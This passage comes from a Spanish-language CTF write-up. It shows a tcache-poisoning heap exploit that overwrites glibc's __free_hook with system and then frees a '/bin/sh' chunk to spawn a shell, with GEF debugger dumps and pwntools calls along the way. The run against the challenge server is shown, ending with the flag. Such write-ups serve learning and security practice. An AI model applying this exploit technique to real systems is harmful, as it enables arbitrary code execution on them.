b
'X'
 
*
 
0x
18
 
+
 p64(
0x
21
) 
+
 p64(
glibc
.
sym
.__free_hook))
```

Nótese que la lista de Tcache 0x20 está corrupta y el puntero fd apunta a __free_hook :

```
gef> 
bins tcache

---------------------- Tcachebins for arena 'main_arena' ----------------------

tcachebins[idx=0, size=0x20, @
0x556137576050
] count=2
 -> 
Chunk
(addr=
0x556137576b70
, size=
0x20
, flags=
PREV_INUSE
, fd=
0x7fd2ff7ed8e8
, bk=
0x556137576010
)
 -> 
Chunk
(addr=
0x7fd2ff7ed8d8
, size=
0x0
, flags=, fd=0x000000000000, bk=0x000000000000)
tcachebins[idx=14, size=0x100, @
0x5561375760c0
] count=6
 -> 
Chunk
(addr=
0x556137576450
, size=
0x100
, flags=
PREV_INUSE
, fd=
0x556137576560
, bk=
0x556137576010
)
 -> 
Chunk
(addr=
0x556137576550
, size=
0x100
, flags=
PREV_INUSE
, fd=
0x556137576660
, bk=
0x556137576010
)
 -> 
Chunk
(addr=
0x556137576650
, size=
0x100
, flags=
PREV_INUSE
, fd=
0x556137576760
, bk=
0x556137576010
)
 -> 
Chunk
(addr=
0x556137576750
, size=
0x100
, flags=
PREV_INUSE
, fd=
0x556137576860
, bk=
0x556137576010
)
 -> 
Chunk
(addr=
0x556137576850
, size=
0x100
, flags=
PREV_INUSE
, fd=
0x556137576960
, bk=
0x556137576010
)
 -> 
Chunk
(addr=
0x556137576950
, size=
0x100
, flags=
PREV_INUSE
, fd=0x000000000000, bk=
0x556137576010
)

[+]
 Found 8 chunks in tcache.
```

Ahora, podemos asignar dos chunks de tamaño 0x20 , y el segundo se colocará en __free_hook :

```
s
 
=
 
do_str
(
0x
18
, 
b
'/bin/sh'
)

 
do_str
(
0x
18
, p64(
glibc
.
sym
.system))
```

Veamos si tenemos la dirección de system en __free_hook :

```
gef> 
x/gx &__free_hook

0x7fd2ff7ed8e8
 <
__free_hook
>: 0x00007fd2ff44f420

gef> 
x/gx (void*) __free_hook

0x7fd2ff44f420
 <
system
>: 0xfa66e90b74ff8548
```

Muy bien, así que en este punto, estaremos llamando a system cada vez que ejecutemos free . Por lo tanto, si eliminamos el chunk anterior, que contiene "/bin/sh" , estaremos ejecutando system("/bin/sh") y tendremos una shell :

```
do_del
(
s
)
```

Aquí la tenemos:

```
$
 
python3

[
*
] './chall'
 Arch: amd64-64-little
 RELRO: 
Full RELRO

 Stack: 
Canary found

 NX: 
NX enabled

 PIE: 
PIE enabled

 RUNPATH: 
b'.'

[
+
] Starting local process './chall': pid 3295687
[
*
] running in new terminal: ['/usr/bin/gdb', '-q', './chall', '3295687', '-x', '/tmp/pwn3wxiodgv.gdb']
[
+
] Waiting for debugger: Done
[
*
] Heap base address: 0x556137576000
[
+
] Glibc base address: 0x7fd2ff400000
[
*
] Switching to interactive mode

$
 ls
chall Dockerfile flag.txt ld-linux-x86-64.so.2 libc.so.6 solve.py
```

## Flag

Ejecutemos el exploit de forma remota:

```
$
 
python3
 
solve.py
 mc.ax 32526
[
*
] './chall'
 Arch: amd64-64-little
 RELRO: 
Full RELRO

 Stack: 
Canary found

 NX: 
NX enabled

 PIE: 
PIE enabled

 RUNPATH: 
b'.'

[
+
] Opening connection to mc.ax on port 32526: Done
[
*
] Heap base address: 0x5cb86eb40000
[
+
] Glibc base address: 0x7d812429c000
[
*
] Switching to interactive mode

$
 ls
flag.txt
run

$
 cat flag.txt
dice{tkjctf_lmeow_fee9c2ee3952d7b9479306ddd8e477ca}
```

El exploit completo se puede encontrar aquí: solve.py .
